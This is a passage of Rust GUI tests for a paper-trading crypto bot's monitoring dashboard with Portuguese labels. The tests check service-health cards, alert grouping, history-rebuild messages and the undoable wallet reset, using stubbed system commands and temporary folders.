                if program == system::DF {
                    return Ok("Avail 1B-blocks\n900000000000 1900000000000\n".into());
                }
                if args[1] != "show" {
                    return Err("janela de teste: nenhum comando é executado".into());
                }
                let since = SystemClock.now_ms() / 1000 - 3 * 3600;
                let robots = robots::ROBOTS.iter().map(|r| r.unit);
                let units = [system::COLLECTOR_UNIT].into_iter().chain(robots);
                let block = |unit| {
                    format!(
                        "Id={unit}\nLoadState=loaded\nActiveState=active\nSubState=running\n\
                         UnitFileState=enabled\nActiveEnterTimestamp=@{since}\n"
                    )
                };
                Ok(units.map(block).collect::<Vec<_>>().join("\n"))
            }
        }

        let Some(data) = std::env::var_os("CRYPTOBOT_SCRATCH_WINDOW") else {
            return;
        };
        let data = std::fs::canonicalize(data).unwrap();
        let real = Store::home_root().unwrap();
        assert!(!data.starts_with(&real), "{data:?} is the real data folder");
        let mut options = options();
        options.event_loop_builder = Some(Box::new(|builder| {
            builder.with_any_thread(true);
        }));
        run(Scratch, gate_files(data), options).unwrap();
    }

    fn count(harness: &Harness<'_>, label: &str) -> usize {
        harness.query_all_by_label(label).count()
    }

    #[test]
    fn a_healthy_machine_shows_every_card_ok() {
        let screen = render(healthy());

        assert_eq!(count(&screen, "ok"), 9);
        screen.get_by_label("Tudo em ordem.");
        screen.get_by_label("DINHEIRO FICTÍCIO");
        // The top bar; the two services say the same in their cards.
        assert_eq!(count(&screen, "rodando"), 3);
    }

    #[test]
    fn a_broken_machine_says_what_is_wrong_in_words() {
        let screen = render(broken());

        assert_eq!(count(&screen, "problema"), 3);
        assert_eq!(count(&screen, "atenção"), 2);
        // Four cards, plus the run state in the top bar.
        assert_eq!(count(&screen, "sem dados"), 5);
        assert_eq!(count(&screen, "ok"), 0);
        screen.get_by_label("O serviço falhou (exit-code).");
        // The line under the title names the cards, the worst first.
        screen.get_by_label_contains(
            "Problema: Coletor de dados, Evento mais novo na rede, Espaço livre em disco · \
             Atenção: Foto de token mais nova, Últimos avisos",
        );
    }

    #[test]
    fn alerts_of_the_last_hour_are_apart_and_counted_as_listed() {
        const HOUR: i64 = 3_600_000;
        let alert = |at_ms, kind: &str, count| health::AlertLine {
            at_ms,
            kind: kind.into(),
            text: "original".into(),
            count,
        };
        let mut snapshot = healthy();
        snapshot.alerts = Some(vec![
            alert(NOW - 2 * HOUR, "data_gap", 5),
            alert(NOW - 60_000, "daily_summary", 1),
            alert(NOW - 30_000, "kill_switch", 2),
        ]);

        let screen = render(snapshot);

        screen.get_by_label("3 avisos recentes");
        screen.get_by_label("Na última hora");
        screen.get_by_label("Antes");
        screen.get_by_label_contains("compras pausadas ou retomadas (2×)");
        screen.get_by_label_contains("período sem dados (5×)");
        screen.get_by_label("Atenção: Últimos avisos.");
    }

    #[test]
    fn the_fonts_draw_the_accents() {
        let screen = render(healthy());
        let missing: Vec<char> = screen.ctx.fonts_mut(|fonts| {
            "áàâãéêíóôõúçÁÉÍÓÚÇ·×…–?"
                .chars()
                .filter(|c| !fonts.has_glyph(&FontId::proportional(14.0), *c))
                .collect()
        });

        assert_eq!(missing, Vec::<char>::new());
    }

    /// The live screen with the run 21 hours behind its delay.
    fn rebuilding() -> Snapshot {
        let ledger = audit::tests::fixture();
        let prices = priced(&ledger);
        let mut snapshot = live_snapshot(ledger, &prices);
        snapshot.rebuild = Some(health::Rebuild {
            at_ms: Some(NOW - 21 * 3_600_000),
            left_ms: 21 * 3_600_000,
            eta_ms: Some(200_000),
            done: 0.5,
        });
        snapshot.total_differs_since = Some(NOW - 3_600_000);
        snapshot
    }

    #[test]
    fn the_live_screen_says_it_is_rebuilding_up_to_when_and_how_long_is_left() {
        let screen = live_screen(rebuilding());

        let at = health::when(NOW - 21 * 3_600_000);
        screen.get_by_label_contains(&format!("Reconstruindo o histórico: chegou a {at}"));
        screen.get_by_label_contains("faltam 21 h de histórico · cerca de 4 min");
        screen.get_by_label("reconstruindo");
        assert!(screen.query_by_label_contains("Agora ·").is_none());
        // Nothing is called wrong meanwhile.
        assert!(screen.query_by_label_contains("difere do status").is_none());
    }

    #[test]
    fn the_top_bar_says_the_collector_is_restarting() {
        let mut snapshot = healthy();
        snapshot.newest_event_ms = Some(NOW - 100_000);
        snapshot.collector.as_mut().unwrap().since_ms = Some(NOW - 80_000);

        let screen = render(snapshot);

        screen.get_by_label("Coletor reiniciando há 80 s");
        assert!(screen.query_by_label_contains("Dados há").is_none());
    }

    #[test]
    fn a_reset_that_emptied_the_screen_says_so_and_offers_to_undo_it() {
        let since_ms = NOW - 600_000;
        let before = wallet::Wallet::default();
        let mut snapshot = live_screen_reset(since_ms);
        let mut screen = live_screen(snapshot.clone());
        let said = format!(
            "Carteira zerada em {}: só contam os trades a partir daí; os anteriores \
             continuam guardados.",
            health::when(since_ms)
        );
        for name in ["Decisões de compra", "Trades fechados", "Posições abertas"] {
            tab(&mut screen, name);
            // The curve and the list.
            assert_eq!(screen.query_all_by_label(&said).count(), 2, "{name}");
        }
        // The header's button, the curve's and the list's.
        assert_eq!(screen.query_all_by_label("Desfazer").count(), 3);
        screen.get_all_by_label("Desfazer").last().unwrap().click();
        screen.run();
        assert_eq!(screen.state().live.wallet, Some(before));

        snapshot.rebuild = rebuilding().rebuild;
        let screen = live_screen(snapshot);
        let later = "Os novos trades aparecem depois que o histórico for reconstruído.";
        assert_eq!(screen.query_all_by_label_contains(later).count(), 2);
    }

    /// The fixture run under a wallet reset after everything in it.
    fn live_screen_reset(since_ms: i64) -> Snapshot {
        let ledger = audit::tests::fixture();
        let prices = priced(&ledger);
        let stored = wallet::Stored {
            wallet: wallet::Wallet {
                since_ms,
                ..wallet::Wallet::default()
            },
            previous: Some(wallet::Wallet::default()),
            error: None,
        };
        let mut snapshot = live_snapshot(ledger.clone(), &prices);
        snapshot.book = Some(Arc::new(wallet::book(&ledger, stored, Some(&prices), None)));
        snapshot
    }

    /// A run folder as the bot leaves it, with the recorded run's log.
    fn write_run(folder: &Path) {
        std::fs::create_dir_all(folder).unwrap();
        let mut status = healthy().run.unwrap();
        status.updated_ms = SystemClock.now_ms();
        status.state = "stopped".into();
        let status = serde_json::to_string(&status).unwrap();
        std::fs::write(folder.join("status.json"), status).unwrap();
        std::fs::write(folder.join("audit.jsonl"), audit::tests::FIXTURE).unwrap();
    }

    #[test]
    fn the_second_run_is_watched_on_the_same_screen_with_its_own_wallet() {
        let dir = tempfile::TempDir::new().unwrap();
        let data = dir.path().join("data");
        write_run(&data.join("paper/1-model_signal"));
        let alone = window(dir.path(), Hung { reads_too: false }, Screen::Live);
        assert!(alone.query_by_label("Prova na rede").is_none());

        write_run(&data.join("paper-real"));
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Live);
        window.get_by_label("Teste principal");
        window.get_by_label_contains("Dinheiro fictício nas duas");
        click(&mut window, "Prova na rede");
        click(&mut window, "Zerar carteira");
        click(&mut window, "Zerar");

        assert!(data.join("paper-real/wallet.jsonl").is_file());
        assert!(!data.join("paper/wallet.jsonl").exists());
    }
}
